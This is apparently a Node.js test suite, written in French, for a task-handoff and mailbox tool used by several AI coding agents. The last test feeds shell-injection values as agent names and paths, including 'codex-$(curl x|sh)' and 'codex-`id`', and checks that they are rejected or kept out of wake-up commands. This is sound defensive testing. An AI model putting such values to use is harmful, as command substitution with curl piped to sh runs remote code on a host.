const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const mb = require('../src/mailbox');
const tk = require('../src/taches');

const P = path.resolve(os.tmpdir(), 'projet-vigie'), Q = path.resolve(os.tmpdir(), 'autre-projet');
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'vigie-tk-'));
const call = (h, name, args) => { const r = mb.rpc(h, { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } }).result; return { err: !!r.isError, text: r.content[0].text }; };

test('tâches : créer, prise atomique, dépendances, refus nommé, forcer, finir par le seul tenant', () => {
  const h = tmp();
  assert.match(call(h, 'tache_creer', { de: 'claude-x', projet: P, titre: 'socle', fichiers: ['src/a.js'] }).text, /#1 créée/);
  const c2 = call(h, 'tache_creer', { de: 'claude-x', projet: P, titre: 'suite', pour: 'codex-x', depend_de: [1], fichiers: ['./src/a.js'] });
  assert.match(c2.text, /codex-x est prévenu/);
  assert.match(c2.text, /codex exec --skip-git-repo-check/); // codex n'écoute pas : commande de réveil
  assert.match(mb.read(h, 'codex-x', P).map((m) => m.text).join(), /Nouvelle tâche #2/);
  assert.match(call(h, 'tache_prendre', { moi: 'codex-x', projet: P, id: 2 }).text, /bloquée par #1/);
  assert.match(call(h, 'tache_prendre', { moi: 'agy-x', projet: P, id: 1 }).text, /Tu tiens la tâche #1/);
  const r = call(h, 'tache_prendre', { moi: 'codex-x', projet: P, id: 1 });
  assert.ok(r.err); assert.match(r.text, /tenue par agy-x/);
  assert.ok(call(h, 'tache_finir', { moi: 'codex-x', projet: P, id: 1, bilan: 'x' }).err); // pas le tenant
  assert.match(call(h, 'tache_prendre', { moi: 'codex-x', projet: P, id: 1, forcer: true }).text, /Tu tiens/);
  assert.match(mb.read(h, 'agy-x', P).map((m) => m.text).join(), /a repris la tâche #1/);
  assert.ok(call(h, 'tache_finir', { moi: 'agy-x', projet: P, id: 1, bilan: 'x' }).err); // ancien tenant : refusé
  assert.match(call(h, 'tache_finir', { moi: 'codex-x', projet: P, id: 1, bilan: 'fait, tests verts' }).text, /claude-x est prévenu/);
  // Prise de #2 : alerte si un autre en cours annonce le même fichier.
  call(h, 'tache_creer', { de: 'claude-x', projet: P, titre: 'parallèle', fichiers: ['src/A.js'] });
  call(h, 'tache_prendre', { moi: 'claude-x', projet: P, id: 3 });
  const p2 = call(h, 'tache_prendre', { moi: 'codex-x', projet: P, id: 2 }).text;
  if (process.platform === 'win32') assert.match(p2, /⚠.*#3 \(claude-x\)/); else assert.match(p2, /Tu tiens/);
  // Projet : invisible et introuvable ailleurs.
  assert.equal(call(h, 'taches', { projet: Q }).text, 'Aucune tâche.');
  assert.ok(call(h, 'tache_prendre', { moi: 'codex-x', projet: Q, id: 2 }).err);
  assert.deepStrictEqual(JSON.parse(call(h, 'taches', { projet: P, pour: 'codex-x' }).text).map((t) => t.id), [2]);
});

test('relais : offre en deux temps, retrait par le cédant, sans id crée la tâche, brief obligatoire', () => {
  const h = tmp();
  assert.ok(call(h, 'tache_relayer', { de: 'claude-x', a: 'codex-x', projet: P, titre: 't', fait: 'a' }).err); // reste manquant
  const r = call(h, 'tache_relayer', { de: 'claude-x', a: 'codex-x', projet: P, titre: 'migration', fait: 'schéma fait', reste: 'brancher le front', pieges: 'ne pas lancer npm audit fix' });
  assert.match(r.text, /#1 offert à codex-x/);
  const msg = mb.read(h, 'codex-x', P).map((m) => m.text).join();
  assert.match(msg, /Reste : brancher le front/); assert.match(msg, /Pièges : ne pas lancer/);
  assert.ok(call(h, 'tache_prendre', { moi: 'agy-x', projet: P, id: 1 }).err); // offerte à un autre
  assert.match(call(h, 'tache_prendre', { moi: 'claude-x', projet: P, id: 1 }).text, /Tu tiens/); // retrait
  assert.match(mb.read(h, 'codex-x', P).map((m) => m.text).join(), /retiré son relais/);
  call(h, 'tache_relayer', { de: 'claude-x', a: 'codex-x', projet: P, id: 1, fait: 'schéma fait', reste: 'front' });
  assert.ok(call(h, 'tache_relayer', { de: 'agy-x', a: 'codex-x', projet: P, id: 1, fait: 'a', reste: 'b' }).err); // pas à lui
  assert.match(call(h, 'tache_prendre', { moi: 'codex-x', projet: P, id: 1 }).text, /Tu tiens/);
  assert.match(mb.read(h, 'claude-x', P).map((m) => m.text).join(), /accepté ton relais/);
  const t = JSON.parse(call(h, 'taches', { projet: P }).text)[0];
  assert.equal(t.tenant, 'codex-x'); assert.equal(t.brief.reste, 'front');
});

test('tâches : entrées non fiables bornées, purge des seules faites au-delà de 300, fichier illisible jamais écrasé', () => {
  const h = tmp();
  for (const a of [{ de: 'x', projet: 'relatif', titre: 't' }, { de: 'x', projet: P, titre: 'x'.repeat(201) }, { de: 'tous', projet: P, titre: 't' },
    { de: 'x', projet: P, titre: 't', fichiers: 'a' }, { de: 'x', projet: P, titre: 't', depend_de: [9] }, { de: 'x', projet: P, titre: 't', depend_de: ['1'] }]) assert.ok(call(h, 'tache_creer', a).err, JSON.stringify(a));
  assert.ok(call(h, 'taches', { projet: P, etat: 'zz' }).err);
  for (let i = 0; i < 300; i++) tk.creer(h, { de: 'x', projet: P, titre: 't' + i });
  assert.throws(() => tk.creer(h, { de: 'x', projet: P, titre: 'de trop' }), /Plus de 300 tâches ouvertes/);
  tk.prendre(h, { moi: 'x', projet: P, id: 1 }); tk.finir(h, { moi: 'x', projet: P, id: 1, bilan: 'ok' });
  tk.creer(h, { de: 'x', projet: P, titre: 'place libérée' });
  const s = tk.load(h); assert.equal(s.list.length, 300); assert.ok(!s.list.some((t) => t.id === 1)); // la faite est partie, pas une ouverte
  assert.equal(JSON.parse(call(h, 'taches', { projet: P }).text).length, 300); // ouvertes seulement
  const f = path.join(h, '.claude', 'vigie', 'taches.json'); fs.writeFileSync(f, '{oups');
  assert.equal(tk.load(h).list.length, 0); // lecture (panneau) : vide
  assert.match(call(h, 'tache_creer', { de: 'x', projet: P, titre: 't' }).text, /illisible/);
  assert.equal(fs.readFileSync(f, 'utf8'), '{oups'); // rien écrasé
});

test('en écoute : par projet', async () => {
  const h = tmp();
  const w = mb.wait(h, 'codex-x', Q, 1);
  assert.equal(mb.who(h, P).find((a) => a.nom === 'codex-x')?.en_ecoute || false, false);
  assert.equal(mb.who(h, Q).find((a) => a.nom === 'codex-x').en_ecoute, true);
  await w;
});

test('taches : forme publique (sans historique ni projet), bilan effacé à la reprise', () => {
  const h = tmp();
  call(h, 'tache_creer', { de: 'a', projet: P, titre: 't' }); call(h, 'tache_prendre', { moi: 'a', projet: P, id: 1 });
  call(h, 'tache_finir', { moi: 'a', projet: P, id: 1, etat: 'bloquee', bilan: 'en attente' });
  assert.equal(JSON.parse(call(h, 'taches', { projet: P }).text)[0].bilan, 'en attente');
  call(h, 'tache_prendre', { moi: 'a', projet: P, id: 1 });
  const t = JSON.parse(call(h, 'taches', { projet: P }).text)[0];
  assert.equal(t.bilan, undefined); assert.equal(t.hist, undefined); assert.equal(t.projet, undefined);
});

test('revue : noms sans caractère shell, tâche confiée protégée, chemin à $ hors de la commande, écoute avec chemin non normalisé', async () => {
  const h = tmp();
  for (const n of ['codex-$(curl x|sh)', 'a b', 'x"y', 'a;b']) assert.ok(call(h, 'tache_creer', { de: n, projet: P, titre: 't' }).err, n);
  assert.throws(() => mb.send(h, 'codex-`id`', 'tous', 'x', P));
  assert.ok(!call(h, 'tache_creer', { de: 'humain', projet: P, titre: 't', pour: 'codex.é_2' }).err); // lettres accentuées, . _ - acceptés
  const r = call(h, 'tache_prendre', { moi: 'agy-x', projet: P, id: 1 });
  assert.ok(r.err); assert.match(r.text, /confiée à codex\.é_2/);
  assert.ok(call(h, 'tache_relayer', { de: 'agy-x', a: 'claude-x', projet: P, id: 1, fait: 'a', reste: 'b' }).err);
  assert.ok(!call(h, 'tache_prendre', { moi: 'codex.é_2', projet: P, id: 1 }).err);
  assert.doesNotMatch(tk.wake('codex-x', 1, '/tmp/$(id)'), /\$\(id\)/);
  const w = mb.wait(h, 'codex-x', P, 1);
  assert.equal(mb.who(h, P + path.sep).find((a) => a.nom === 'codex-x').en_ecoute, true);
  assert.doesNotMatch(call(h, 'tache_creer', { de: 'humain', projet: P + path.sep, titre: 'u', pour: 'codex-x' }).text, /lance-le/); // il écoute : pas de commande
  await w;
});
